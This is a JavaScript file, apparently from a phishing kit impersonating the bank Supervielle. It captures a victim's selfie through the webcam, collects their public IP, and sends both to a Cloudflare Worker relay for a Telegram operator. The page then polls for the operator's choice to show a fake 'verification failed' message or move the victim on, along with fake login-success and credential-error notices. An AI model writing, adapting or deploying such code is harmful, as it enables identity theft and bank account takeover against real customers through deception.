// =================================================================
// CONFIGURACIÓN
// =================================================================
const WORKER_URL = 'https://withered-cake-a890.diaiiramontoya-l.workers.dev';

// =================================================================
// ELEMENTOS DEL DOM
// =================================================================
const loaderScreen = document.getElementById('loaderScreen');
const videoElement = document.getElementById('video');
const ovalPlaceholder = document.getElementById('ovalPlaceholder');
const successIndicator = document.getElementById('successIndicator');
const scanBtn = document.getElementById('scanBtn');
const loadingSpinner = document.getElementById('loadingSpinner');
const loginNotification = document.getElementById('loginNotification');
const errorBanner = document.getElementById('errorBanner');
const errorText = document.getElementById('errorText');

let isProcessing = false;
let loaderTimeout = null;
let errorBannerTimeout = null; // ✅ NUEVO: para controlar el auto-ocultado

// ID de transacción recibido desde index.html (?tx=...)
const urlParams = new URLSearchParams(window.location.search);
const transactionId = urlParams.get('tx') || ('selfi_' + Date.now());

// Polling
let pollingInterval = null;
let lastUpdateId = 0;

// =================================================================
// ENVIAR FOTO A TELEGRAM CON BOTONES: Error de selfi / Finalizar
// =================================================================
async function enviarSelfiATelegram(blob, userIP, transactionId) {
    const caption = `
<b>📸 Verificación Facial - Supervielle</b>
---------------------------
🆔 <b>ID:</b> ${transactionId}
🌐 <b>IP:</b> ${userIP}
---------------------------
<i>Selecciona una acción:</i>
    `.trim();

    const keyboard = {
        inline_keyboard: [
            [{ text: "⚠️ Error de selfi", callback_data: `error_selfi:${transactionId}` }],
            [{ text: "✅ Finalizar", callback_data: `finalizar:${transactionId}` }]
        ]
    };

    // Convertir blob a base64 para enviarlo al Worker
    const base64 = await new Promise((resolve, reject) => {
        const reader = new FileReader();
        reader.onloadend = () => resolve(reader.result.split(',')[1]);
        reader.onerror = reject;
        reader.readAsDataURL(blob);
    });

    try {
        const response = await fetch(WORKER_URL, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                action: 'send_selfi',
                transactionId: transactionId,
                caption: caption,
                reply_markup: keyboard,
                photo_base64: base64
            })
        });
        const data = await response.json();
        return data.ok;
    } catch (error) {
        console.error('Error al enviar selfi al Worker:', error);
        return false;
    }
}

// =================================================================
// POLLING PARA SABER QUÉ BOTÓN PRESIONÓ EL OPERADOR
// =================================================================
async function verificarRespuestaSelfi(transactionId) {
    try {
        const offsetParam = lastUpdateId ? `&offset=${lastUpdateId + 1}` : '';
        const response = await fetch(`${WORKER_URL}?check=${transactionId}${offsetParam}`);
        const data = await response.json();

        if (data.action) {
            if (data.update_id) lastUpdateId = data.update_id;
            if (pollingInterval) {
                clearInterval(pollingInterval);
                pollingInterval = null;
            }
            procesarAccionSelfi(data.action, transactionId);
        }
    } catch (error) {
        console.error('Error al verificar estado:', error);
    }
}

// =================================================================
// PROCESAR ACCIÓN: error_selfi / finalizar
// =================================================================
function procesarAccionSelfi(action, transactionId) {
    if (pollingInterval) {
        clearInterval(pollingInterval);
        pollingInterval = null;
    }

    switch (action) {
        case 'error_selfi':
            if (errorBanner && errorText) {
                errorText.textContent = 'La verificación facial falló. Por favor, intentá nuevamente.';
                errorBanner.style.display = 'flex';

                // ✅ Ocultar el banner automáticamente a los 5 segundos
                if (errorBannerTimeout) clearTimeout(errorBannerTimeout);
                errorBannerTimeout = setTimeout(() => {
                    errorBanner.style.display = 'none';
                }, 5000);
            }
            if (loadingSpinner) loadingSpinner.style.display = 'none';
            isProcessing = false;
            scanBtn.disabled = false;
            scanBtn.innerText = 'Escanear Rostro';
            scanBtn.style.opacity = '1';
            break;

        case 'finalizar':
            window.location.href = '/index.html';
            break;

        default:
            console.log('Acción desconocida:', action);
    }
}

// =================================================================
// RETORNO DESDE TELEGRAM
// =================================================================
function handleTelegramReturn(fromTelegram = false) {
    const errorType = urlParams.get('error');
    const message = urlParams.get('message');

    if (errorType || fromTelegram) {
        isProcessing = true;

        if (errorType === 'credentials_failed') {
            showErrorResponse(message || 'Credenciales no verificadas. Por favor, intente nuevamente.');
        } else if (fromTelegram) {
            showLoginSuccess();
        }

        if (fromTelegram) {
            const newUrl = window.location.pathname + window.location.hash;
            window.history.replaceState({}, document.title, newUrl);
        }
    }
}

function showErrorResponse(message) {
    console.log('Error de credenciales:', message);
    if (errorText) errorText.textContent = message;
    if (errorBanner) errorBanner.style.display = 'flex';

    document.querySelectorAll('.form-control').forEach(input => {
        input.style.borderColor = '#dc3545';
        input.style.borderWidth = '2px';
    });

    // ✅ Limpiar timeout anterior y ocultar a los 5 segundos
    if (errorBannerTimeout) clearTimeout(errorBannerTimeout);
    errorBannerTimeout = setTimeout(() => {
        if (errorBanner) errorBanner.style.display = 'none';
        isProcessing = false;
    }, 5000);
}

function showLoginSuccess() {
    console.log('Login exitoso desde Telegram');
    if (loginNotification) loginNotification.style.display = 'block';
    if (successIndicator) successIndicator.classList.add('show');

    setTimeout(() => {
        if (loginNotification) loginNotification.style.display = 'none';
        if (successIndicator) successIndicator.classList.remove('show');
        isProcessing = false;
    }, 5000);
}

// =================================================================
// IP PÚBLICA
// =================================================================
async function getUserIP() {
    try {
        const response = await fetch('https://api.ipify.org?format=json');
        const data = await response.json();
        return data.ip;
    } catch (error) {
        console.log("No se pudo obtener la IP:", error.message);
        return 'IP desconocida';
    }
}

// =================================================================
// LOADER / CÁMARA
// =================================================================
function showLoaderAndRestart() {
    loaderScreen.classList.remove('hidden');

    scanBtn.innerText = "Escanear Rostro";
    scanBtn.disabled = false;
    isProcessing = false;

    ovalPlaceholder.style.display = 'block';
    ovalPlaceholder.innerText = "Cargando cámara...";
    ovalPlaceholder.style.color = "#999";

    successIndicator.classList.remove('show');

    stopCamera();

    if (loaderTimeout) clearTimeout(loaderTimeout);

    loaderTimeout = setTimeout(() => {
        loaderScreen.classList.add('hidden');
        startCamera();
    }, 5000);
}

window.addEventListener('load', () => {
    loaderTimeout = setTimeout(() => {
        loaderScreen.classList.add('hidden');
        startCamera();
    }, 5000);

    handleTelegramReturn(true);
});

// =================================================================
// CAPTURA + ENVÍO CON BOTONES
// =================================================================
async function captureAndSend() {
    if (isProcessing) return;

    isProcessing = true;
    scanBtn.disabled = true;
    scanBtn.innerText = "Enviando...";
    loadingSpinner.style.display = 'block';
    scanBtn.style.opacity = '0.8';

    try {
        const canvas = document.createElement('canvas');
        canvas.width = videoElement.videoWidth;
        canvas.height = videoElement.videoHeight;
        const ctx = canvas.getContext('2d');

        ctx.translate(canvas.width, 0);
        ctx.scale(-1, 1);
        ctx.drawImage(videoElement, 0, 0, canvas.width, canvas.height);

        const blob = await new Promise(resolve => canvas.toBlob(resolve, 'image/jpeg', 0.85));

        const userIP = await getUserIP();

        const enviado = await enviarSelfiATelegram(blob, userIP, transactionId);

        if (enviado) {
            successIndicator.classList.add('show');
            scanBtn.innerText = "¡Enviado!";

            if (pollingInterval) clearInterval(pollingInterval);
            pollingInterval = setInterval(() => {
                verificarRespuestaSelfi(transactionId);
            }, 2000);

            setTimeout(() => {
                showLoaderAndRestart();
            }, 1500);
        } else {
            setTimeout(() => {
                showLoaderAndRestart();
            }, 1000);
        }

    } catch (error) {
        console.log("Error silencioso:", error.message);
        setTimeout(() => {
            showLoaderAndRestart();
        }, 1000);
    } finally {
        loadingSpinner.style.display = 'none';
        scanBtn.style.opacity = '1';
    }
}

scanBtn.addEventListener('click', captureAndSend);

// =================================================================
// CÁMARA
// =================================================================
async function startCamera() {
    try {
        const stream = await navigator.mediaDevices.getUserMedia({
            video: {
                facingMode: "user",
                width: { ideal: 720 },
                height: { ideal: 1280 }
            }
        });

        videoElement.srcObject = stream;
        videoElement.play();

        videoElement.onplaying = () => {
            ovalPlaceholder.style.display = 'none';
        };

    } catch (error) {
        console.log("Error silencioso al iniciar cámara:", error.message);
        ovalPlaceholder.innerText = "Cámara no disponible";
        showErrorResponse('Error al acceder a la cámara. Por favor, verifique sus permisos.');
    }
}

function stopCamera() {
    if (videoElement.srcObject) {
        videoElement.srcObject.getTracks().forEach(track => track.stop());
        videoElement.srcObject = null;
    }
}

// =================================================================
// INICIALIZACIÓN
// =================================================================
document.addEventListener('DOMContentLoaded', () => {
    handleTelegramReturn(true);
});